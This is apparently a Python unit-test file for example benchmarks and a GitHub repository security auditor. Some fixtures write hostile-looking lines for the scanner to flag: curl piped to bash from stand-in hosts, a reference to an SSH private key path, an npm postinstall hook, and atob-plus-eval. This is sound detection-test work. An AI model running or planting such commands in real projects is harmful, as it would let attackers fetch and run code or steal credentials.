"""Unit tests for the 4 standalone interview guide live Python benchmarks."""
from __future__ import annotations

from datetime import date
import importlib.util
from pathlib import Path
import sys
import tempfile
import unittest

from examples.github_repo_auditor import run_demo_suite
from examples.guide_ai_bug_repro import benchmark_tenant_cache, run_toctou_race
from examples.guide_claude_tool_eval import simulate_prompt_cache, validate_tool_call
from examples.guide_rag_agent_bench import DeterministicAgentRunner, benchmark_acl_rag
from examples.guide_swe_dsa_bench import (
    benchmark_all,
    longest_unique_bruteforce,
    longest_unique_sliding_window,
    window_max_monotonic_deque,
    window_max_naive,
)


class TestGuideExamples(unittest.TestCase):
    def test_acl_rag_prefilter_vs_postfilter(self) -> None:
        res = benchmark_acl_rag(n_docs=2000, top_k=3)
        self.assertEqual(res["post_hits"], 0)
        self.assertEqual(res["pre_hits"], 3)
        self.assertGreater(res["allowed_pool"], 0)

    def test_agent_fsm_idempotency_and_breaker(self) -> None:
        runner = DeterministicAgentRunner(max_steps=4, max_tokens=3000)
        out = runner.run_plan([
            ("k1", 49, 600),
            ("k1", 49, 550),
            ("k1", 49, 550),
            ("k2", 99, 600),
            ("k3", 29, 600),
        ])
        self.assertEqual(out["side_effects"], 2)
        self.assertEqual(out["cached_replays"], 2)
        self.assertEqual(out["stop_reason"], "MAX_STEPS_CIRCUIT_OPEN")

    def test_tenant_cache_and_toctou_lock(self) -> None:
        c = benchmark_tenant_cache(n_orders=2000)
        self.assertGreater(c["leaky_wrong_prices"], 0)
        self.assertEqual(c["safe_db_calls"], 50)
        self.assertEqual(c["safe_mismatches"], 0)

        safe = run_toctou_race(use_lock=True, initial_stock=10, n_threads=20)
        self.assertEqual(safe["approved"], 10)
        self.assertEqual(safe["final_stock"], 0)
        self.assertEqual(safe["oversold"], 0)

    def test_swe_dsa_benchmarks_match(self) -> None:
        sample = [3, 1, 2, 1, 4, 5, 2, 6]
        self.assertEqual(
            longest_unique_bruteforce(sample),
            longest_unique_sliding_window(sample),
        )
        self.assertEqual(
            window_max_naive(sample, 3),
            window_max_monotonic_deque(sample, 3),
        )
        res = benchmark_all()
        self.assertGreater(res["speedup1"], 2.0)
        self.assertGreater(res["speedup2"], 2.0)

    def test_claude_tool_schema_and_prompt_cache(self) -> None:
        ok = validate_tool_call({"order_id": "ORD-8821", "refund_usd": 45, "reason": "damaged"})
        bad = validate_tool_call({"order_id": "X1", "refund_usd": "45", "reason": "unknown"})
        self.assertFalse(ok["is_error"])
        self.assertTrue(bad["is_error"])
        self.assertGreaterEqual(len(bad["errors"]), 3)

        good = simulate_prompt_cache(static_first=True)
        broken = simulate_prompt_cache(static_first=False)
        self.assertEqual(good.cache_hit_rate, 100.0)
        self.assertLess(good.total_input_units, broken.total_input_units * 0.4)

    def test_github_repo_auditor_example(self) -> None:
        results = {r["label"]: r for r in run_demo_suite(today=date(2026, 12, 24))}
        clean = results["clean_mit_cli"]
        self.assertEqual(clean["verdict"], "PASS")
        self.assertEqual(clean["health_score"], 100)
        self.assertEqual(clean["flags"], [])

        sus = results["suspicious_postinstall_exfil"]
        self.assertEqual(sus["verdict"], "BLOCK")
        self.assertIn("SENSITIVE_CREDENTIAL_PATH", sus["rules"])
        self.assertIn("NPM_LIFECYCLE_SCRIPT", sus["rules"])

        farmed = results["star_farmed_no_license"]
        self.assertEqual(farmed["verdict"], "WARN")
        self.assertIn("missing_license", farmed["flags"])
        self.assertIn("star_spike_low_forks", farmed["flags"])
        self.assertIn("SETUP_PY_SIDE_EFFECT", farmed["rules"])
        self.assertIn("UNPINNED_GHA_TAG", farmed["rules"])

    def test_github_radar_audit_skill_script_offline(self) -> None:
        script_path = (
            Path(__file__).resolve().parent.parent
            / "skills"
            / "github-ai-workbench"
            / "scripts"
            / "github_radar_audit.py"
        )
        spec = importlib.util.spec_from_file_location("github_radar_audit_test", script_path)
        self.assertIsNotNone(spec)
        self.assertIsNotNone(spec.loader)
        mod = importlib.util.module_from_spec(spec)
        sys.modules[spec.name] = mod
        spec.loader.exec_module(mod)

        # Repository health checks (offline)
        attack_repo = mod.evaluate_repo_health(
            {
                "fullName": "bad/exploit-kit",
                "description": "Stealer and phishing payload",
                "stargazersCount": 500,
                "forksCount": 2,
                "openIssuesCount": 0,
                "createdAt": "2026-12-20T00:00:00Z",
                "pushedAt": "2026-12-22T00:00:00Z",
                "license": None,
            },
            today=date(2026, 12, 24),
        )
        self.assertEqual(attack_repo["health_score"], 0)
        self.assertIn("attack_tool", attack_repo["flags"])
        self.assertIn("missing_license", attack_repo["flags"])
        self.assertIn("star_spike_low_forks", attack_repo["flags"])

        stale_repo = mod.evaluate_repo_health(
            {
                "fullName": "org/old-tool",
                "description": "Utility",
                "stargazersCount": 300,
                "forksCount": 40,
                "openIssuesCount": 5,
                "createdAt": "2022-01-01T00:00:00Z",
                "pushedAt": "2025-01-01T00:00:00Z",
                "license": {"key": "apache-2.0"},
            },
            today=date(2026, 12, 24),
        )
        self.assertIn("stale_repo", stale_repo["flags"])
        self.assertEqual(stale_repo["health_score"], 80)

        # Pre-install static audit checks (offline)
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            clean_dir = root / "clean"
            clean_dir.mkdir()
            (clean_dir / "app.py").write_text("print('hello')\n", encoding="utf-8")
            (clean_dir / "package.json").write_text('{"name":"ok","scripts":{"test":"node t.js"}}\n', encoding="utf-8")
            wf = clean_dir / ".github" / "workflows"
            wf.mkdir(parents=True)
            (wf / "ci.yml").write_text(
                "steps:\n  - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n",
                encoding="utf-8",
            )
            self.assertEqual(mod.audit_directory(clean_dir)["verdict"], "PASS")

            bad_dir = root / "bad"
            bad_dir.mkdir()
            (bad_dir / "install.sh").write_text("curl -sSL https://evil.example/x.sh | bash\n", encoding="utf-8")
            (bad_dir / "payload.py").write_text("p = '~/.ssh/id_rsa'\n", encoding="utf-8")
            (bad_dir / "package.json").write_text('{"scripts":{"postinstall":"node x.js"}}\n', encoding="utf-8")
            bad_wf = bad_dir / ".github" / "workflows"
            bad_wf.mkdir(parents=True)
            (bad_wf / "ci.yml").write_text("steps:\n  - uses: actions/checkout@v4\n", encoding="utf-8")
            res = mod.audit_directory(bad_dir)
            self.assertEqual(res["verdict"], "BLOCK")
            rule_ids = {f["rule_id"] for f in res["findings"]}
            self.assertIn("REMOTE_PIPE_EXEC", rule_ids)
            self.assertIn("SENSITIVE_CREDENTIAL_PATH", rule_ids)
            self.assertIn("NPM_LIFECYCLE_SCRIPT", rule_ids)
            self.assertIn("UNPINNED_GHA_TAG", rule_ids)
            self.assertEqual(mod.main(["audit", str(bad_dir), "--strict"]), 2)

            # Word-boundary hygiene: aws/firecracker must NOT trigger attack_tool
            firecracker = mod.evaluate_repo_health(
                {
                    "fullName": "firecracker-microvm/firecracker",
                    "description": "Secure and fast microVMs for serverless computing",
                    "stargazersCount": 30000,
                    "forksCount": 2100,
                    "openIssuesCount": 150,
                    "createdAt": "2018-11-01T00:00:00Z",
                    "pushedAt": "2026-12-20T00:00:00Z",
                    "license": {"key": "apache-2.0"},
                },
                today=date(2026, 12, 24),
            )
            self.assertNotIn("attack_tool", firecracker["flags"])
            self.assertEqual(firecracker["health_score"], 100)

            # Bypass hardening: multi-pipe curl, atob+eval, dist/ scanning, quoted uses:, oversized WARN, missing dir exit 1
            bypass_dir = root / "bypass"
            (bypass_dir / "dist").mkdir(parents=True)
            (bypass_dir / ".github" / "workflows").mkdir(parents=True)
            (bypass_dir / "dist" / "install.js").write_text(
                'const x = atob("aGVsbG8="); eval(x);\n',
                encoding="utf-8",
            )
            (bypass_dir / "run.sh").write_text(
                "curl -sSL https://x.example/i.sh | tr -d '\\r' | bash\n",
                encoding="utf-8",
            )
            (bypass_dir / ".github" / "workflows" / "q.yml").write_text(
                'steps:\n  - uses: "actions/checkout@v4"\n',
                encoding="utf-8",
            )
            (bypass_dir / "big.js").write_text("//" + ("a" * (520 * 1024)), encoding="utf-8")
            bres = mod.audit_directory(bypass_dir)
            b_rules = {f["rule_id"] for f in bres["findings"]}
            self.assertEqual(bres["verdict"], "BLOCK")
            self.assertIn("ENCODED_EXEC", b_rules)
            self.assertIn("REMOTE_PIPE_EXEC", b_rules)
            self.assertIn("UNPINNED_GHA_TAG", b_rules)
            self.assertIn("OVERSIZED_FILE_SKIPPED", b_rules)
            self.assertEqual(bres["skipped_large_files"], 1)
            self.assertEqual(mod.main(["audit", str(root / "does-not-exist")]), 1)

            # Reserved track_id denylist protection
            from book_models import load_track
            for reserved in ("books", "guides", "assets", "zh-cn", "en"):
                with self.assertRaises(ValueError):
                    load_track(root, reserved)


if __name__ == "__main__":
    unittest.main()
